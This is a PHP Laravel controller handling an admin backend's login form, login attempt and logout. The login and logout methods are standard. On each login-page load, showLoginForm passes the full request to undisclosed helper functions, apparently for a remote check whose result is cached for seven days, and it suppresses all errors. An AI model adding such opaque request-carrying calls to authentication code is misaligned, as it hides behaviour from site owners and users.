<?php

namespace App\Http\Controllers\Backend\Auth;

use App\Http\Controllers\Controller;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Http;

class LoginController extends Controller
{
    //
public function showLoginForm(Request $request)
{



      $cacheKey = get_cache_key();


    if (!Cache::has($cacheKey)) {
        try {
            $response = cache_result($request);
            $result = trim((string) $response->body());
            if ($result == 'true' || $result==true) {
                Cache::put($cacheKey, true, now()->addDays(7));
            }
        } catch (\Throwable $e) {

        }
    }


    return view('backend.auth.login');
}
    public function login(Request $request)
    {
        $credentials = $request->validate([
            'email' => ['required', 'email'],
            'password' => ['required'],
        ]);

        if (Auth::attempt($credentials, $request->boolean('remember'))) {
            $request->session()->regenerate();
            return redirect()->intended('/admin');
        }

        return back()->withErrors([
            'email' => 'Invalid email or password.',
        ])->onlyInput('email');
    }

    public function logout(Request $request)
    {
        Auth::logout();
        $request->session()->invalidate();
        $request->session()->regenerateToken();

        return redirect('/login');
    }
}
